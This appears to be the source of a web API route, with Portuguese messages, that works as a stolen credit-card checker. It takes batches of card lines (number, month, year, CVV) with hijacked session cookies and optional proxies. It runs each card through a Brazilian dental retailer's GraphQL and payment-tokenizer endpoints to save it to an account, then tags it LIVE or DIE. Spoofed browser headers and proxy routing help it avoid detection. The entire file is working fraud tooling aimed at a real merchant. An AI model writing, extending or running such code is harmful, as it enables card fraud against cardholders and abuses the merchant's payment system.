const SURYADENTAL_GRAPHQL_URL = 'https://www.suryadental.com.br/graphql'

function parseProxyString(proxyStr) {
  // Formato: host:porta:username:password
  if (!proxyStr) return null
  const parts = proxyStr.trim().split(':')
  if (parts.length !== 4) return null
  const [host, port, username, password] = parts
  if (!host || !port || !username || !password) return null
  return { host, port: parseInt(port), username, password }
}

function formatCookies(cookieObj) {
  return Object.entries(cookieObj)
    .map(([k, v]) => `${k}=${v}`)
    .join('; ')
}

function getBrowserHeaders(additionalHeaders = {}) {
  return {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'application/json',
    'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'Accept-Encoding': 'gzip, deflate, br',
    'Cache-Control': 'no-cache',
    'Pragma': 'no-cache',
    'Sec-Fetch-Dest': 'empty',
    'Sec-Fetch-Mode': 'cors',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Ch-Ua': '"Not_A Brand";v="8", "Chromium";v="120"',
    'Sec-Ch-Ua-Mobile': '?0',
    'Sec-Ch-Ua-Platform': '"Windows"',
    ...additionalHeaders,
  }
}

async function fetchJson(etapa, url, options, proxyConfig) {
  let fetchOptions = { ...options }

  if (proxyConfig) {
    const proxyUrl = `http://${proxyConfig.username}:${proxyConfig.password}@${proxyConfig.host}:${proxyConfig.port}`

    // Importa dinamicamente para uso em serverless
    try {
      const { HttpProxyAgent } = await import('http')
      const { HttpsProxyAgent } = await import('https')

      const isHttps = url.startsWith('https')
      const Agent = isHttps ? HttpsProxyAgent : HttpProxyAgent

      const proxyAgent = new Agent(proxyUrl)
      fetchOptions.agent = proxyAgent

      console.log(`📡 Usando proxy: ${proxyConfig.host}:${proxyConfig.port}`)
    } catch (err) {
      console.warn('⚠️ Proxy não disponível neste ambiente serverless')
    }
  }

  const res = await fetch(url, fetchOptions)
  const text = await res.text()
  try {
    return JSON.parse(text)
  } catch {
    const tipo = res.headers.get('content-type') || 'sem content-type'
    const inicio = text.slice(0, 120).replace(/\s+/g, ' ')
    throw new Error(`${etapa}: HTTP ${res.status} (${tipo}) não retornou JSON: ${inicio}`)
  }
}

async function getTokenizerUrl(cookies, proxyConfig) {
  const query = `query getPagarmeCardTokenizerUrl {
    getPagarmeCardTokenizerUrl
  }`

  const data = await fetchJson('Suryadental (tokenizador)', SURYADENTAL_GRAPHQL_URL, {
    method: 'POST',
    headers: {
      ...getBrowserHeaders({
        'Content-Type': 'application/json',
        'Referer': 'https://www.suryadental.com.br/',
        'Origin': 'https://www.suryadental.com.br',
        'Cookie': formatCookies(cookies),
      }),
    },
    body: JSON.stringify({ query }),
  }, proxyConfig)

  const url = data?.data?.getPagarmeCardTokenizerUrl

  if (!url) {
    throw new Error('Suryadental não retornou URL do tokenizador (sessão pode ter expirado)')
  }

  return url
}

async function tokenizeCard(tokenizerUrl, numero, mes, ano, cvv, proxyConfig) {
  const payload = {
    type: 'card',
    card: {
      number: numero,
      holder_name: 'CARD HOLDER',
      exp_month: String(parseInt(mes, 10)),
      exp_year: ano.slice(-2),
      cvv: cvv,
    },
  }

  const data = await fetchJson('Mundipagg (tokenização)', tokenizerUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  }, proxyConfig)

  const cardHash = data?.id

  if (!cardHash) {
    throw new Error('Mundipagg: tokenização falhou')
  }

  return cardHash
}

async function saveCustomerCard(cardHash, cookies, proxyConfig) {
  const mutation = `mutation SaveCustomerCard($input: SaveCustomerCardInput!) {
    saveCustomerCard(input: $input) {
      success
      message
      card {
        id
        brand
        last_four_digits
      }
    }
  }`

  const data = await fetchJson('Suryadental (SaveCustomerCard)', SURYADENTAL_GRAPHQL_URL, {
    method: 'POST',
    headers: {
      ...getBrowserHeaders({
        'Content-Type': 'application/json',
        'Referer': 'https://www.suryadental.com.br/',
        'Origin': 'https://www.suryadental.com.br',
        'Cookie': formatCookies(cookies),
      }),
    },
    body: JSON.stringify({
      query: mutation,
      variables: {
        input: {
          card_hash: cardHash,
          is_primary: true,
        },
      },
    }),
  }, proxyConfig)

  const result = data?.data?.saveCustomerCard

  if (!result) {
    throw new Error('Suryadental: resposta inválida')
  }

  if (result.success) {
    const brand = result.card?.brand || 'unknown'
    const lastFour = result.card?.last_four_digits || '????'
    return { status: 'LIVE', mensagem: `LIVE — ${brand} final ${lastFour}` }
  }

  return { status: 'DIE', mensagem: `DIE — ${result.message || 'Recusado'}` }
}

function validateCard(numero, mes, ano, cvv) {
  const numStr = String(numero).replace(/\D/g, '')
  const mesInt = parseInt(mes, 10)
  const anoInt = parseInt(ano, 10)
  const cvvStr = String(cvv).replace(/\D/g, '')

  return (
    numStr.length >= 12 && numStr.length <= 19 &&
    mesInt >= 1 && mesInt <= 12 &&
    anoInt >= 2000 &&
    cvvStr.length >= 3 && cvvStr.length <= 4
  )
}

async function scanLine(linha, cookies, proxyConfig) {
  const start = Date.now()
  const elapsed = () => Date.now() - start

  try {
    if (!linha || typeof linha !== 'string') {
      return { linha: String(linha), status: 'ERROR', mensagem: 'Formato inválido', tempo_ms: 0 }
    }

    const [numero, mes, anoRaw, cvv] = linha.split('|').map(s => s.trim()).slice(0, 4)

    if (!numero || !mes || !anoRaw || !cvv) {
      return { linha, status: 'ERROR', mensagem: 'Formato: CC|MM|AAAA|CVV', tempo_ms: elapsed() }
    }

    const ano = anoRaw.length === 2 ? `20${anoRaw}` : anoRaw

    if (!validateCard(numero, mes, ano, cvv)) {
      return { linha, status: 'ERROR', mensagem: 'Cartão inválido', tempo_ms: elapsed() }
    }

    const tokenizerUrl = await getTokenizerUrl(cookies, proxyConfig)
    const cardHash = await tokenizeCard(tokenizerUrl, numero, mes, ano, cvv, proxyConfig)
    const { status, mensagem } = await saveCustomerCard(cardHash, cookies, proxyConfig)

    return { linha, status, mensagem, tempo_ms: elapsed() }
  } catch (err) {
    const mensagem = err?.message || 'Erro ao validar cartão'
    console.error(`❌ Erro ao validar cartão: ${mensagem}`)
    return { linha, status: 'ERROR', mensagem, tempo_ms: elapsed() }
  }
}

export async function POST(request) {
  let body
  try {
    body = await request.json()
  } catch {
    return Response.json({ error: 'JSON inválido' }, { status: 400 })
  }

  const { cards, cookies, proxy } = body || {}

  if (!cookies || typeof cookies !== 'object' || Array.isArray(cookies) || Object.keys(cookies).length === 0) {
    return Response.json(
      { error: 'Cookies não enviados. Configure os cookies em /cookies' },
      { status: 400 }
    )
  }

  if (!Object.values(cookies).every(v => typeof v === 'string')) {
    return Response.json({ error: 'Cookies devem ser strings' }, { status: 400 })
  }

  if (!Array.isArray(cards) || cards.length === 0) {
    return Response.json({ error: 'cards deve ser um array não vazio' }, { status: 400 })
  }

  if (cards.length > 100) {
    return Response.json({ error: 'Máximo 100 cartões por requisição' }, { status: 400 })
  }

  const proxyConfig = proxy ? parseProxyString(proxy) : null
  if (proxy && !proxyConfig) {
    return Response.json({ error: 'Formato de proxy inválido. Use: host:porta:usuario:senha' }, { status: 400 })
  }

  const results = await Promise.all(cards.map(linha => scanLine(linha, cookies, proxyConfig)))

  return Response.json({ results })
}
